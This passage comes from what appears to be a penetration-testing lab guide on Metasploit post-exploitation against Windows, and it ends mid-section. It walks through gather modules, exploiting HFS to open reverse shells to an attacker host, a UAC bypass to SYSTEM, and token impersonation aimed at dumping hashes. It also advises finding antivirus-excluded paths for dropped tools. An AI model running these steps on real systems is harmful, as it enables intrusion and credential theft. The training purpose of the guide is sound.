msf5 post(windows/gather/enum_logged_on_users) > set SESSION 1
msf5 post(windows/gather/enum_logged_on_users) > run

Current Logged Users
====================

 SID  User
 ---  ----
 S-1-5-21-2563855374-3215282501-1490390052-500 WIN-OMCNBKR66MN\Administrator

[+] Results saved in:
    /root/.msf4/loot/
    20211124045935_windows_post_10.2.23.169_host.users.activ_656575.txt

Recently Logged Users
=====================

 SID  Profile Path
 ---  ------------
 S-1-5-18 %systemroot%\system32\config\systemprofile
 S-1-5-19 C:\Windows\ServiceProfiles\LocalService
 S-1-5-20 C:\Windows\ServiceProfiles\NetworkService
 S-1-5-21-2563855374-3215282501-1490390052-500 C:\Users\Administrator
```

Part by part:

- `CURRENT true` lists who is logged on now. `RECENT true` lists profiles
  that have logged on before.
- The SID is the security identifier. The last group of digits is the
  relative ID, or RID. `-500` is always the built-in Administrator. `-501`
  is Guest. `-1008` and above are ordinary accounts.
- `S-1-5-18`, `S-1-5-19`, and `S-1-5-20` are SYSTEM, LOCAL SERVICE, and
  NETWORK SERVICE. They have profile paths but no interactive login.
- The `[+] Results saved in` line is the loot path. Every gather module
  prints one.

Installed applications:

```text
msf5 post(windows/gather/enum_applications) > run

[*] Enumerating applications installed on WIN-OMCNBKR66MN

Installed Applications
======================

 Name                                Version
 ----                                -------
 AWS PV Drivers                      8.3.3
 AWS Tools for Windows               3.15.1084
 Amazon SSM Agent                    2.3.842.0
 EC2ConfigService                    4.9.4222.0
 Mozilla Firefox 80.0.1 (x86 en-US)  80.0.1
 Mozilla Maintenance Service         80.0.1
 aws-cfn-bootstrap                   1.4.33
```

The list is the host's story. AWS drivers and the SSM agent mean this is an
EC2 instance, not a physical server. Firefox 80.0.1 is an old browser with
known flaws, which is a client-side path. Duplicate rows for the same
product are normal: the registry stores one entry per install context.

**Useful variations:**

- `set SESSION 1` once, then `run` each gather module in turn.
- `use post/windows/gather/enum_patches` to check missing patches.
- `use post/windows/gather/checkvm` to confirm a virtual machine.
- `use post/windows/gather/enum_domain` to find the domain and its
  controllers.

**Common mistakes and fixes:**

- Running a gather module with no `SESSION`. Fix: it errors immediately.
  Set the session first.
- Reading `hashdump` failure as "not SYSTEM". Fix: check `getuid` first. If
  it says SYSTEM, the problem is the process architecture. Migrate.
- Using the migrate module with no `NAME`. Fix: use `pgrep` and `migrate`
  instead, or set `NAME notepad.exe`.
- Forgetting that `setg` persists. Fix: `setg RHOSTS` stays set for the
  whole console session. Change it when you change target.

**Worked example.** You create a workspace, set `RHOSTS` globally, and scan
10.2.23.169. Port 80 runs HFS 2.3, so you exploit it and land session 1.
`getsystem` succeeds with technique 1 and `getuid` says SYSTEM. `hashdump`
fails with "The parameter is incorrect", so you note it and move on. You run
`enum_logged_on_users` and `enum_applications`, and the loot paths give you
two files to attach to the report.

**Lab question angle:** "Which module lists logged-on users?" Answer:
`post/windows/gather/enum_logged_on_users`. "What does RID 500 mean?"
Answer: the built-in Administrator account. "Why did `hashdump` fail after
`getsystem`?" Answer: the session was in a 32-bit process on a 64-bit host,
so migrate to a 64-bit process.

**Why it works and how defenders stop it:** these modules read registry
keys, WMI, and the file system with the privileges of the session. A SYSTEM
session can read all of it. Defenders reduce what a stolen admin token can
reach, log WMI queries, and alert on the registry paths these modules touch.

**Memory aid:** eight questions, one session, one loot file each.

### 3.12 Reading Loot and the Remaining Gather Modules

**In one line:** `loot` is the index of every file a module wrote, and the
last three gather modules cover antivirus exclusions, patches, and shares.

**Theory in simple words.** Every module that produces a file stores it
under `/root/.msf4/loot/` and records a row in the `loot` table. The file
name encodes the workspace, the host, the module, and a random suffix. The
table is how you find the file again without reading the console scrollback.

The three remaining gather modules from the slides cover different ground.
`enum_av_excluded` reads the antivirus exclusion lists, which tell you where
the defender has told the scanner not to look. `enum_patches` compares the
installed patches against a list. `enum_shares` lists the SMB shares the
host publishes.

Analogy: a filing cabinet with an index card for every document. The card
tells you which drawer, and the drawer holds the evidence.

**How it works:**

1. Each gather module writes its output to a text file.
2. The module prints the path in a `[+] Results saved in` line.
3. `loot` lists every path for the current workspace.
4. You read the file with `cat` in msfconsole, or open it on disk.
5. The file name tells you the host and the module even if the table is
   gone.

**Hands-on: read the index, then the three modules.**

The loot table:

```text
msf5 post(windows/gather/enum_applications) > loot

Loot
====

host         service            type        name
----         -------            ----        ----
10.2.23.169  host.users.active  text/plain  active_users.txt
10.2.23.169  host.users.recent  text/plain  recent_users.txt
10.2.23.169  host.applications  text/plain  applications.txt
```

The `path` and `info` columns are dropped here to fit the page. Each path
follows the
same shape:

```text
/root/.msf4/loot/
20211124045935_windows_post_10.2.23.169_host.users.activ_656575.txt
```

Part by part:

- `20211124045935` is the timestamp: 2021-11-24, 04:59:35.
- `windows_post` is the workspace.
- `10.2.23.169` is the host.
- `host.users.activ` is the service label, truncated to fit the column.
- `656575` is a random suffix so two runs do not overwrite each other.

Antivirus exclusions:

```text
msf5 post(windows/gather/enum_av_excluded) > set SESSION 1
msf5 post(windows/gather/enum_av_excluded) > run

[*] Enumerating Excluded Paths for AV on WIN-OMCNBKR66MN
[+] Found Windows Defender

No extension exclusions for Windows Defender
No path exclusions for Windows Defender
No process exclusions for Windows Defender
```

The module found Windows Defender and three empty exclusion lists. That is a
finding in itself: no exclusions means the defender is watching every path,
so anything you drop on disk is scanned. If the lists had entries, those
paths would be the safe places to write.

Patches:

```text
msf5 post(windows/gather/enum_computers) > search enum_patches
   0  post/windows/gather/enum_patches  normal  No
      Windows Gather Applied Patches

msf5 post(windows/gather/enum_patches) > set SESSION 1
msf5 post(windows/gather/enum_patches) > run
[-] Known bug in WMI query, try migrating to another process
```

The module's options are `KB`, a comma-separated list of patches to look
for, and `MSFLOCALS`, which also checks for missing patches that have a
local MSF module. The run failed with a message that tells you exactly what
to do: the WMI query broke in the process the session is in, so migrate to
another process and run it again. This is the second time in two blocks that
migration is the fix. That is not a coincidence. A Meterpreter session
inherits the limits of its host process, and moving it is the standard
repair.

Shares:

```text
msf5 post(windows/gather/enum_shares) > set SESSION 1
msf5 post(windows/gather/enum_shares) > run

[*] Running against session 1

The following shares were found:
[*] Name: print$
```

The capture ends there. `print$` is the printer driver share, which every
Windows install publishes. The options are `CURRENT`, `ENTERED`, and
`RECENT`: current shares, UNC paths typed into the Run dialog, and recently
mapped shares. The last two are the interesting ones, because they record
where the user has been.

**Useful variations:**

- `loot -t text/plain` filters by type.
- `loot -S 10.2.23.169` filters by search term.
- `cat <loot path>` reads the file without leaving the console.
- `use post/windows/gather/enum_av_excluded` before you drop any tool, so
  you know where it will survive.

**Common mistakes and fixes:**

- Losing a loot path because the console scrolled. Fix: `loot` lists them
  all, and the file name contains the host.
- Reading empty AV exclusions as "no antivirus". Fix: it means Defender is
  installed with default settings. The `[+] Found Windows Defender` line is
  the product.
- Running `enum_patches` and stopping at the WMI error. Fix: migrate to
  another process and run it again.
- Treating `print$` as a data share. Fix: it holds printer drivers. Look at
  the other shares.

**Worked example.** After the two gather modules in block 3.11, `loot` shows
three files. You read the applications file and see Firefox 80.0.1, which is
old enough to have public exploits. You run `enum_av_excluded` and learn
Defender has no exclusions, so a dropped tool will be scanned. You run
`enum_patches`, get the WMI error, migrate, and run it again.

**Lab question angle:** "Where are loot files stored?" Answer:
`/root/.msf4/loot/`. "What does an empty AV exclusion list mean?" Answer:
the antivirus scans every path, so there is no safe place to write. "What
fixes the WMI error in `enum_patches`?" Answer: migrate to another process.

**Why it works and how defenders stop it:** the loot table is local to your
machine, so there is nothing to defend. The modules themselves read
configuration that administrators rarely audit. Defenders should review AV
exclusions, because an exclusion is a hole someone asked for, and they
should log WMI queries from unexpected processes.

**Memory aid:** `loot` is the index, the file name is the address.

### 3.13 Bypassing UAC: The Concept and the Recon

**In one line:** UAC gives an administrator two tokens, and the filtered one
is why `getsystem` fails on a host where you are already an admin.

**Theory in simple words.** User Account Control (UAC) is a Windows security
feature introduced in Windows Vista. It prevents unauthorized changes to the
operating system by requiring approval from an administrator before a
process runs with full administrative rights. When an administrator logs in,
Windows creates two access tokens: a full one and a filtered one. Explorer
and everything it starts run with the filtered token. When a program asks
for elevation, Windows shows the consent dialog, and only then does the
process get the full token.

The dialog is the part you have seen:

```text
User Account Control
Do you want to allow this app to make changes to your device?

Windows Command Processor

Verified publisher: Microsoft Windows

Show more details

        Yes        No
```

`Verified publisher: Microsoft Windows` is the detail that matters for the
bypass. Windows trusts its own signed binaries. If an attacker can make a
trusted binary load attacker code, the code inherits the trust and elevates
without a prompt.

Analogy: a staff-only door that opens for anyone wearing the company
uniform. You cannot buy a uniform, but you can climb into the laundry cart
that a uniformed employee pushes through.

**How it works:**

1. You land a session as a user who is in the local Administrators group.
2. `getuid` shows the user, not SYSTEM.
3. `getsystem` fails, because the filtered token lacks the privileges it
   needs.
4. `getprivs` shows which privileges the token actually has.
5. `net localgroup administrators` confirms the account is an admin.
6. The gap between "is an admin" and "has admin rights" is UAC.
7. A UAC bypass module closes that gap and gives you a second session with
   an unfiltered token.

**Hands-on: prove the gap.**

The setup and scan:

```text
msf6 > workspace -a UACBypass
[*] Added workspace: UACBypass
[*] Workspace: UACBypass

msf6 > setg RHOSTS 10.2.29.131
RHOSTS => 10.2.29.131

msf6 > db_nmap -sV 10.2.29.131
```

The scan result:

```text
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49156/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49163/tcp open  msrpc       Microsoft Windows RPC
```

The same HFS 2.3 on port 80 as block 3.11, so the same module:

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > run

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/86LmdmeR9uJ
[*] Local IP: http://10.10.5.2:8080/86LmdmeR9uJ
[*] Server started.
[*] Sending a malicious request to /
[*] Payload request received: /86LmdmeR9uJ
[*] Sending stage (200262 bytes) to 10.2.29.131
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.29.131:49191)
[!] Tried to delete %TEMP%\baLpquYZy.vbs, unknown result
[*] Server stopped.
```

The `[!]` line about the VBS file is cleanup that could not confirm success.
It does not affect the session. The `warning: URI.escape is obsolete` lines
that appear in the capture are Ruby deprecation notices from the module
code, not errors.

Then the host:

```text
meterpreter > sysinfo
Computer        : VICTIM
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

meterpreter > getuid
Server username: VICTIM\admin
```

`VICTIM\admin` is a local account. `Architecture : x64` and
`Meterpreter : x64/windows` agree, so the session is already in a 64-bit
process. That detail matters in the next block.

The failure:

```text
meterpreter > getsystem
[-] 2001: Operation failed: Access is denied. The following was attempted:
[-] Named Pipe Impersonation (In Memory/Admin)
[-] Named Pipe Impersonation (Dropper/Admin)
[-] Token Duplication (In Memory/Admin)
[-] Named Pipe Impersonation (RPCSS variant)
```

`getsystem` tried four techniques and all four were denied. The error code
2001 is a Windows access denied. The reason is in the next output.

The privileges the token actually holds:

```text
meterpreter > getprivs

Enabled Process Privileges
==========================

 Name
 ----
 SeChangeNotifyPrivilege
 SeIncreaseWorkingSetPrivilege
 SeShutdownPrivilege
 SeTimeZonePrivilege
 SeUndockPrivilege
```

Five privileges, and none of them is useful for escalation. There is no
`SeDebugPrivilege`, which is what you need to open a SYSTEM process. There
is no `SeImpersonatePrivilege`, which is what you need to steal a token.
There is no `SeAssignPrimaryTokenPrivilege`. This is the filtered token: an
administrator's token with the dangerous privileges removed.

The group membership:

```text
meterpreter > shell
C:\Users\admin\AppData\Roaming\Microsoft\Windows\Start Menu\
Programs\Startup>net users

User accounts for \\VICTIM

----------------------------------------------------------------------------
admin                    Administrator            Guest
The command completed successfully.

C:\Users\admin\AppData\Roaming\Microsoft\Windows\Start Menu\
Programs\Startup>net localgroup administrators

Alias name     administrators
Comment        Administrators have complete and unrestricted access
               to the computer/domain

Members

----------------------------------------------------------------------------
admin
Administrator
The command completed successfully.
```

`admin` is in the Administrators group. `net users` shows three accounts and
`net localgroup administrators` shows two members. So the account has admin
rights on paper and a filtered token in practice. That is the gap UAC
creates, and it is exactly what the next block closes.

**Useful variations:**

- `getprivs` before and after a bypass. The difference in the list is the
  proof the bypass worked.
- `shell` then `whoami /priv` for the same list from a command prompt.
- `shell` then `whoami /groups` to see the integrity level. A filtered token
  runs at medium integrity; an elevated one runs at high.

**Common mistakes and fixes:**

- Reading `getsystem` failure as "the exploit did not give me admin". Fix:
  `getuid` and `net localgroup administrators` both say admin. The problem
  is the token, not the account.
- Trying `getsystem` repeatedly. Fix: it will fail the same way every time.
  Bypass UAC first.
- Confusing the account name with the privilege level. Fix: an
  administrator's process can still run with a filtered token.
- Forgetting that `shell` opens a new channel. Fix: type `exit` to return to
  Meterpreter, or press Ctrl+C and confirm.

**Worked example.** You exploit HFS and land as `VICTIM\admin`. `getsystem`
fails with access denied. `getprivs` shows five harmless privileges, and
`net localgroup administrators` shows the account is an admin. You now know
the token is filtered, so the next step is a UAC bypass, not another
`getsystem`.

**Lab question angle:** "Why does `getsystem` fail on an admin account?"
Answer: UAC gives the process a filtered token without the privileges
`getsystem` needs. "Which privilege is missing that matters most?" Answer:
`SeDebugPrivilege`, and also `SeImpersonatePrivilege`. "What is the error
code?" Answer: 2001, access denied.

**Why it works and how defenders stop it:** UAC is a boundary between a
medium-integrity process and a high-integrity one. It stops silent
elevation, not determined elevation. Defenders set UAC to the highest level,
remove admin rights from daily-use accounts, and monitor for processes that
spawn from trusted binaries with unexpected children.

**Memory aid:** admin on paper, filtered in the token.

### 3.14 Bypassing UAC with bypassuac_injection

**In one line:** the injection module loads your payload into a
Microsoft-signed process, so the new process gets the full token without a
consent prompt.

**Theory in simple words.** The module is `Windows Escalate UAC Protection
Bypass (In Memory Injection)`, at
`exploit/windows/local/bypassuac_injection`. It uses the trusted publisher
certificate through process injection: it starts a Windows binary that is
signed by Microsoft and is allowed to auto-elevate, injects a DLL into it,
and the DLL runs your payload. Because the host process is trusted, the
payload inherits the elevated token. The module then spawns a second shell
with the UAC flag turned off.

Analogy: the uniform again. You do not forge one. You get inside the
uniformed employee's cart.

**How it works:**

1. You have a session as a local administrator with a filtered token.
2. `use exploit/windows/local/bypassuac_injection` loads the module.
3. `set SESSION 1` points it at your session.
4. `set LPORT 4433` gives the new payload its own port, separate from the
   first session's 4444.
5. The module checks the OS version, the UAC level, and your group
   membership.
6. It uploads a payload DLL, starts a trusted process, and injects.
7. The payload runs with the elevated token and connects back.
8. A second session opens. `getsystem` now works.

**Hands-on: the target mismatch, then the success.**

The module options:

```text
msf6 exploit(windows/local/bypassuac_injection) > show options

Module options (exploit/windows/local/bypassuac_injection):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique
   LHOST     10.10.5.2        yes       The listen address
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Windows x86
```

Read the last block carefully. The payload is `windows/x64/meterpreter`, but
the exploit target is `Windows x86`. Those two lines contradict each other,
and the module will refuse to run.

The first attempt:

```text
msf6 exploit(windows/local/bypassuac_injection) > set SESSION 1
msf6 exploit(windows/local/bypassuac_injection) > set LPORT 4433
msf6 exploit(windows/local/bypassuac_injection) > run

[*] Started reverse TCP handler on 10.10.5.2:4433
[+] Windows 2012 R2 (6.3 Build 9600). may be vulnerable.
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[-] Exploit aborted due to failure: bad-config:
x86 Target Selected for x64 System
[*] Exploit completed, but no session was created.
```

How to read it:

- The four `[+]` lines are the module's pre-checks: the OS version, your
  group membership, the UAC level, and whether the bypass works at that
  level. All four passed.
- `UAC is set to Default` is the middle of the three UAC levels. The bypass
  works at Default and at the level below it, not at "Always notify".
- `bad-config: x86 Target Selected for x64 System` is the refusal. The
  module noticed the architecture mismatch and stopped before doing
  anything.

The fix uses tab completion to see the target names:

```text
msf6 exploit(windows/local/bypassuac_injection) > set TARGET
set TARGET 0  set TARGET 1  set TARGET Windows\ x64  set TARGET Windows\ x86
msf6 exploit(windows/local/bypassuac_injection) > set TARGET Windows\ x64
TARGET => Windows x64
```

The backslash escapes the space. Without it, the console reads `Windows` as
the value and `x64` as a second argument.

The second attempt:

```text
msf6 exploit(windows/local/bypassuac_injection) > run

[*] Started reverse TCP handler on 10.10.5.2:4433
[+] Windows 2012 R2 (6.3 Build 9600). may be vulnerable.
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[*] Uploading the Payload DLL to the filesystem...
[*] Spawning process with Windows Publisher Certificate, to inject into...
[+] Successfully injected payload in to process: 1016
[*] Sending stage (200262 bytes) to 10.2.29.131
[*] Meterpreter session 2 opened (10.10.5.2:4433 -> 10.2.29.131:49200)
```

Part by part:

- `Uploading the Payload DLL` is the payload being written to disk. This
  bypass is not fileless; the DLL touches the disk.
- `Spawning process with Windows Publisher Certificate` is the trusted host
  process starting.
- `Successfully injected payload in to process: 1016` is the injection. The
  number is the process ID.
- `Meterpreter session 2 opened` is the new session, on port 4433, separate
  from session 1 on 4444.

The proof that the token changed:

```text
meterpreter > sysinfo
Computer        : VICTIM
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
Meterpreter     : x64/windows

meterpreter > getuid
Server username: VICTIM\admin

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

`getuid` still says `VICTIM\admin`, because the account did not change. The
token did. `getsystem` now succeeds on the first technique, and the second
`getuid` says SYSTEM. That is the whole point of the bypass: same user, full
token.

**Useful variations:**

- `set TARGET 1` is the same as `set TARGET Windows\ x64`. The number is
  shorter and less error-prone.
- `set LPORT 4444` reuses the first port if the first session is closed.
- `use exploit/windows/local/bypassuac_fodhelper` is a different bypass that
  uses a different trusted binary. When one fails, another may work.
- `use exploit/windows/local/bypassuac` is the older, non-injection variant.

**Common mistakes and fixes:**

- Leaving the target at `Windows x86` on a 64-bit host. Fix: `set TARGET
  Windows\ x64`, or `set TARGET 1`.
- Forgetting the backslash in the target name. Fix: the console splits on
  spaces. Escape it or use the number.
- Running the module on a session that is not an administrator. Fix: the
  `[+] Part of Administrators group!` line must appear. If it does not, the
  bypass cannot work.
- Reusing port 4444 while session 1 is still open. Fix: use a different
  `LPORT`, as the capture does with 4433.
- Expecting `getuid` to change. Fix: it will not. Check `getsystem` instead.

**Worked example.** You have session 1 as `VICTIM\admin` with a filtered
token. You load `bypassuac_injection`, set `SESSION 1` and `LPORT 4433`, and
run. The module aborts with an architecture mismatch. You set `TARGET
Windows\ x64` and run again. It injects into process 1016 and session 2
opens. `getsystem` succeeds and `getuid` returns SYSTEM. You now have the
token you needed for `hashdump` and Mimikatz.

**Lab question angle:** "Which option fixes the x86/x64 error?" Answer:
`TARGET`, set to `Windows x64`. "Which line proves the injection worked?"
Answer: `Successfully injected payload in to process: 1016`. "Why does
`getuid` still show the same user after the bypass?" Answer: the account is
unchanged; only the token's privileges changed.

**Why it works and how defenders stop it:** the module abuses the
auto-elevation rule for signed Windows binaries. The operating system trusts
the binary, so it trusts what the binary loads. Defenders set UAC to "Always
notify", which removes auto-elevation, and they monitor for trusted binaries
that spawn unexpected children or load unsigned DLLs.

**Memory aid:** same user, new token, trusted process as the cart.

### 3.15 Windows Access Tokens

**In one line:** an access token is the object Windows builds at login that
says who you are and what you may do, and every process you start inherits a
copy.

**Theory in simple words.** Windows access tokens are a core element of the
authentication process on Windows, and they are created and managed by the
Local Security Authority Subsystem Service (LSASS). A token identifies and
describes the security context of a process or thread running on the system.
Put simply, it is a temporary key, similar to a web cookie, that gives a
user access to a system or network resource without having to provide
credentials every time a process starts or a resource is accessed.

Tokens are generated by the `winlogon.exe` process every time a user
authenticates successfully. The token includes the identity and privileges
of the user account. It is then attached to the `userinit.exe` process, and
every child process a user starts inherits a copy of the token from its
creator and runs under the same privileges.

Analogy: a wristband at a festival. You show your ticket once at the gate,
and the wristband gets you into every stage for the rest of the day. Every
friend you bring in through the staff entrance gets the same colour
wristband.

**How it works:**

1. A user authenticates. `winlogon.exe` asks LSASS to verify the credentials.
2. LSASS builds a token: the user's SID, the group SIDs, and the privilege
   list.
3. The token is attached to `userinit.exe`, which starts the user's session.
4. Every process the user starts inherits a copy of that token.
5. A process can hold a primary token, which defines its own identity, or an
   impersonation token, which defines who it is acting as for one thread.
6. Attackers care about impersonation tokens because they can be stolen and
   applied to a thread.

The two security levels, which decide how far a stolen token reaches:

| Level | Created by | Where it works |
|---|---|---|
| Impersonate | Non-interactive login or service logon | Local only |
| Delegate | Interactive login, console or RDP | Any trusting system |

Impersonate-level tokens can be used to impersonate a token on the local
system, but not on any external system that uses the token. Delegate-level
tokens pose the largest threat, because they can be used to impersonate
tokens on any system.

**Hands-on: read a token from a shell.**

The slide for this block has no console capture, so the commands below are
the ones that show a token, with the fields to look for. Run them from a
Meterpreter session with `shell`.

```text
meterpreter > shell
C:\Windows\system32>whoami /user
C:\Windows\system32>whoami /groups
C:\Windows\system32>whoami /priv
```

Part by part:

- `whoami /user` prints the account name and its SID. The SID is the
  identity half of the token.
- `whoami /groups` prints every group SID the token carries, plus the
  integrity level. Look for `Mandatory Label\Medium Mandatory Level` on a
  filtered admin token and `High Mandatory Level` on an elevated one.
- `whoami /priv` prints the privilege list with enabled and disabled state.
  This is the half of the token that `getsystem` and the impersonation
  modules care about.

The same information is available without a shell. `getuid` gives the
identity, and `getprivs` gives the privilege list, as block 3.13 showed.

**Useful variations:**

- `whoami /all` prints user, groups, and privileges in one block.
- `getprivs` in Meterpreter enables the privileges it can, which is why its
  output is titled "Enabled Process Privileges".
- `rev2self` in Meterpreter drops back to the session's original token after
  an impersonation.

**Common mistakes and fixes:**

- Thinking a token is a password. Fix: it is a derived object. You cannot
  type it anywhere, but you can apply it to a process.
- Assuming every token reaches the whole domain. Fix: check the level.
  Impersonate tokens are local only.
- Confusing the account with the token. Fix: one account can hold several
  tokens at different integrity levels, which is exactly what UAC does.
- Forgetting that child processes inherit. Fix: that inheritance is why
  migrating into a process owned by another user changes your effective
  identity.

**Worked example.** You land as `VICTIM\admin`. `whoami /groups` shows the
Administrators group and a medium integrity label. `whoami /priv` shows five
privileges and no `SeDebugPrivilege`. The account is an administrator, but
the token is filtered. That single observation explains the `getsystem`
failure in block 3.13 and points at the fix in block 3.14.

**Lab question angle:** "Which process creates access tokens?" Answer:
`winlogon.exe`, with LSASS managing them. "Which token level works on other
systems?" Answer: delegate. "Which level does a service logon create?"
Answer: impersonate.

**Why it works and how defenders stop it:** the token design assumes that a
process's identity should not change often, so tokens are long-lived and
inheritable. That is convenient and it is the weakness. Defenders limit
local admin rights, enable credential Guard where available, and monitor for
token manipulation and unusual process migration.

**Memory aid:** one login, one wristband, every process inherits the colour.

### 3.16 Windows Privileges and the Three That Matter

**In one line:** token impersonation only works if the account holds one of
three privileges, and `getprivs` tells you whether it does.

**Theory in simple words.** The process of impersonating access tokens to
elevate privileges depends on two things: the privileges assigned to the
account you exploited, and the impersonation or delegation tokens that are
available on the host. Three privileges make impersonation possible:

- `SeAssignPrimaryToken`: allows a user to impersonate tokens.
- `SeCreateToken`: allows a user to create an arbitrary token with
  administrative privileges.
- `SeImpersonatePrivilege`: allows a user to create a process under the
  security context of another user, typically with administrative
  privileges.

Analogy: three different keys to the same door. `SeAssignPrimaryToken` lets
you swap the badge you are wearing. `SeCreateToken` lets you print a new
badge. `SeImpersonatePrivilege` lets you walk in behind someone who has one.

**How it works:**

1. You land a session and run `getuid` to see the account.
2. `getprivs` lists the privileges the token holds.
3. If `SeImpersonatePrivilege` is present, you can steal a token from a
   process that has one.
4. If `SeAssignPrimaryToken` is present, you can attach a stolen token to a
   new process.
5. If `SeCreateToken` is present, you can build a token from scratch.
6. Service accounts are the usual source, because a service must be able to
   act on behalf of users.

**Hands-on: read a service account's privileges.**

The capture on page 29 is a session as a service account:

```text
meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Meterpreter     : x64/windows

meterpreter > getuid
Server username: NT AUTHORITY\LOCAL SERVICE
```

`NT AUTHORITY\LOCAL SERVICE` is a built-in service account. It has almost no
rights on the file system, and it has exactly the privileges a service needs
to act for others:

```text
meterpreter > getprivs

Enabled Process Privileges
==========================

 Name
 ----
 SeAssignPrimaryTokenPrivilege
 SeAuditPrivilege
 SeChangeNotifyPrivilege
 SeCreateGlobalPrivilege
 SeImpersonatePrivilege
 SeIncreaseQuotaPrivilege
 SeIncreaseWorkingSetPrivilege
 SeSystemtimePrivilege
 SeTimeZonePrivilege
```

Part by part:

- `SeAssignPrimaryTokenPrivilege` and `SeImpersonatePrivilege` are both
  present. That combination is the classic service account escalation
  setup.
- `SeAuditPrivilege`, `SeCreateGlobalPrivilege`, `SeIncreaseQuotaPrivilege`,
  and `SeSystemtimePrivilege` are service housekeeping privileges. They are
  not directly useful, but they confirm this is a service token.
- `SeChangeNotifyPrivilege` is on almost every token. It means "bypass
  traverse checking" and it is not interesting.
- The list has nine entries. A filtered administrator token, by contrast,
  has five and none of them is dangerous, as block 3.13 showed.

**Useful variations:**

- `getprivs` then `impersonate_token` is the standard pair. The first tells
  you whether it is possible, the second does it.
- `shell` then `whoami /priv` shows the same list with enabled and disabled
  state.
- `use post/windows/escalate/getsystem` is the module form of `getsystem`,
  useful when you want to script it.

**Common mistakes and fixes:**

- Seeing `SeImpersonatePrivilege` and assuming you are already SYSTEM. Fix:
  you have the ability to impersonate, not a token to impersonate. You still
  need a token from another process.
- Confusing `SeAssignPrimaryToken` with `SeCreateToken`. Fix: assign attaches
  an existing token, create builds a new one. Create is rarer and more
  powerful.
- Reading a short privilege list as "no escalation possible". Fix: look for
  the three names. A list of five can still contain
  `SeImpersonatePrivilege`.
- Running `getprivs` in a shell session. Fix: it is a Meterpreter command.
  Use `whoami /priv` in a shell.

**Worked example.** You land as `LOCAL SERVICE` on a Windows 2016 host.
`getprivs` shows `SeAssignPrimaryTokenPrivilege` and
`SeImpersonatePrivilege`. You load Incognito, list the tokens, and find an
administrator token available. You impersonate it and then migrate into a
process that the administrator owns, which turns the impersonation into a
primary token. That is blocks 3.17 and 3.18 in one sentence.

> **ADDED CONTEXT:** the combination of `SeImpersonatePrivilege` and a
> service account is the basis of the "Potato" family of exploits
> (RottenPotato, JuicyPotato, PrintSpoofer). They make a privileged process
> connect to a named pipe you control, then steal the token that arrives.
> `getsystem` technique 1 does the same thing in a simpler form.

**Lab question angle:** "Which privilege lets you create a process as another
user?" Answer: `SeImpersonatePrivilege`. "Which one lets you build a token
from scratch?" Answer: `SeCreateToken`. "Which account type usually holds
these?" Answer: a service account such as LOCAL SERVICE or NETWORK SERVICE.

**Why it works and how defenders stop it:** services must act on behalf of
users, so the operating system grants them impersonation rights. Any code
that runs as the service inherits those rights. Defenders run services under
virtual accounts with minimal privileges, remove `SeImpersonatePrivilege`
where it is not needed, and patch the local privilege escalation flaws that
turn the privilege into SYSTEM.

**Memory aid:** assign, create, impersonate: swap, print, follow.

### 3.17 The Incognito Module

**In one line:** Incognito lists the tokens available on a host and lets you
wear one, and migrating afterwards is what makes the change stick.

**Theory in simple words.** Incognito is a built-in Meterpreter module that
was originally a standalone application. It lets you impersonate user tokens
after successful exploitation. You load it, list the available tokens, and
impersonate one. The module shows two lists: delegation tokens, which are the
valuable ones, and impersonation tokens, which only work locally.

Analogy: a rack of coats by the door. Incognito tells you which coats are
there and lets you put one on. You still have to walk out of the building
wearing it for the disguise to matter.

**How it works:**

1. `load incognito` loads the extension into the current session.
2. `list_tokens -u` lists tokens by user. `-g` lists them by group.
3. The output separates delegation tokens from impersonation tokens.
4. `impersonate_token "DOMAIN\User"` applies a token to the session.
5. `getuid` confirms the new identity.
6. `migrate` into a process owned by that user to make the identity the
   session's primary token.
7. `hashdump` or `creds_all` then works with the new rights.

**Hands-on: from LOCAL SERVICE to Administrator to hashes.**

The starting point, and a failure worth understanding:

```text
meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed:
The parameter is incorrect.
```

`LOCAL SERVICE` cannot read the SAM. The error is the same one from block
3.11, and the cause is the same: the process the session lives in cannot
reach the SAM with its current token.

The file system agrees:

```text
meterpreter > cd C:\\
meterpreter > cd Users
meterpreter > cd Administrator
[-] stdapi_fs_chdir: Operation failed: Access is denied.
```

`LOCAL SERVICE` cannot enter the administrator's profile. That is a useful
negative result: it confirms the token is genuinely limited, not just
missing one privilege.

Load the extension and look at the rack:

```text
meterpreter > load incognito

Loading extension incognito...Success.

meterpreter > list_tokens -u

[-] Warning: Not currently running as SYSTEM,
not all tokens will be available
Call rev2self if primary process token is SYSTEM

Delegation Tokens Available
========================================
